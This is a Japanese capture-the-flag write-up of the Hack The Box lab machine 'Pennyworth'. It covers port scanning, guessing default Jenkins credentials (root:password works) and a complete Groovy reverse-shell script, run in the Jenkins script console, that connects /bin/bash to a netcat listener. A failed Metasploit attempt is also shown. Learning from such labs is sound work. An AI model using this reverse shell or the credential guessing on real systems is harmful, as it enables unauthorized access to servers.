# Machine - Pennyworth

イントロのマシン
 
 CIA(Confidentiality Integrity Availability)

## port scan

#ポート8080  #httpd が空いている。

```text
┌──(kali㉿kali)-[~/htb/pennyworth]
└─$ nmap -sV -sC -Pn pennyworth.htb                               
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2021-11-13 21:57 EST
Nmap scan report for pennyworth.htb (10.129.70.75)
Host is up (0.18s latency).
Not shown: 998 closed ports
PORT     STATE    SERVICE     VERSION
1068/tcp filtered instl_bootc
8080/tcp open     http        Jetty 9.4.39.v20210325
| http-robots.txt: 1 disallowed entry 
|_/
|_http-server-header: Jetty(9.4.39.v20210325)
|_http-title: Site doesn't have a title (text/html;charset=utf-8).

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 28.98 seconds
                                                                
```

## Enumulation

ポート8080を指定して探してみたが、エラーで終わった。
情報なし。

```text
┌──(kali㉿kali)-[~/htb/pennyworth]
└─$ gobuster dir -u  http://pennyworth.htb:8080 -w ~/wordlist/common.txt                                                          1 ⨯
===============================================================
Gobuster v3.1.0
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://pennyworth.htb:8080
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /home/kali/wordlist/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.1.0
[+] Timeout:                 10s
===============================================================
2021/11/13 22:47:33 Starting gobuster in directory enumeration mode
===============================================================
Error: the server returns a status code that matches the provided options for non existing urls. http://pennyworth.htb:8080/0acd565a-361d-45d8-9147-578eda737cbc => 403 (Length: 613). To continue please exclude the status code, the length or use the --wildcard switch                                
```


## Access

ブラウザにログインしてみると、 #Jenkins が動いていた。

それっぽいID/PWで試し見る
```text
admin:admin
guest:guest
user:user
root:root
administrator:password
```

[The top 10 most common passwords list 2021](https://cybernews.com/best-password-managers/most-common-passwords/) を試し見る。
```text
123456
123456789
qwerty
password
12345
qwerty123
1q2w3e
12345678
111111
1234567890
```

```root:password```で運よくログインできた。


```Jenkins 2.289.1```が動いていることが分かった。

## Reverse shell

[Jenkins上でコマンド実行する方法](https://book.hacktricks.xyz/pentesting/pentesting-web/jenkins#code-execution)が記載されている。

Jenkinsでは #Grovy Scriptを実行できるため、
Jenkinsサーバ側で #Reverseshell スクリプトを実行して、
ローカルマシン側で #netcat でリッスンさせる。

```text
//ローカルマシン
$ nc -lnvp 8000
```

[Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  に色々な言語のReverse Shellがある。

[http://10.129.55.24:8080/script](http://10.129.55.24:8080/script)にアクセスして、
下記スクリプトを実行する。

```text
String host="10.0.0.1";
int port=8000;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```


## 別解 mfsconsole

https://book.hacktricks.xyz/pentesting/pentesting-web/jenkins#code-execution

#jenkins を使っていることが分かっていると、
#mfsconsole で攻撃できるらしい・・・？
試してみたがだめだった。

```
msf6 > use auxiliary/scanner/http/jenkins_enum 

msf6 auxiliary(scanner/http/jenkins_enum) > show options
Module options (auxiliary/scanner/http/jenkins_enum):
   Name       Current Setting  Required  Description
   ----       ---------------  --------  -----------
   Proxies                     no        A proxy chain of format type:host:port[,type:host:port][...]
   RHOSTS                      yes       The target host(s), see https://github.com/rapid7/metasploit-framework/wiki/Using-Metasploi
                                         t
   RPORT      80               yes       The target port (TCP)
   SSL        false            no        Negotiate SSL/TLS for outgoing connections
   TARGETURI  /jenkins/        yes       The path to the Jenkins-CI application
   THREADS    1                yes       The number of concurrent threads (max one per host)
   VHOST                       no        HTTP server virtual host

msf6 auxiliary(scanner/http/jenkins_enum) > set RHOSTS pennyworth.htb
RHOSTS => pennyworth.htb
msf6 auxiliary(scanner/http/jenkins_enum) > set RPORT 8080
RPORT => 8080
msf6 auxiliary(scanner/http/jenkins_enum) > show options

Module options (auxiliary/scanner/http/jenkins_enum):

   Name       Current Setting  Required  Description
   ----       ---------------  --------  -----------
   Proxies                     no        A proxy chain of format type:host:port[,type:host:port][...]
   RHOSTS     pennyworth.htb   yes       The target host(s), see https://github.com/rapid7/metasploit-framework/wiki/Using-Metasploi
                                         t
   RPORT      8080             yes       The target port (TCP)
   SSL        false            no        Negotiate SSL/TLS for outgoing connections
   TARGETURI  /jenkins/        yes       The path to the Jenkins-CI application
   THREADS    1                yes       The number of concurrent threads (max one per host)
   VHOST                       no        HTTP server virtual host
  
msf6 auxiliary(scanner/http/jenkins_enum) > run

[+] 10.129.70.75:8080     - Jenkins Version 2.289.1
[*] /jenkins/script restricted (403)
[*] /jenkins/view/All/newJob restricted (403)
[*] /jenkins/asynchPeople/ restricted (403)
[*] /jenkins/systemInfo restricted (403)
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed

```

## 参考

Jenkinsのバージョン番号から、世の中に知られている脆弱性が無いか調査するのも大切とのこと。
下記に重要なJnekinsの攻撃手法の情報アリ
https://github.com/gquere/pwn_jenkins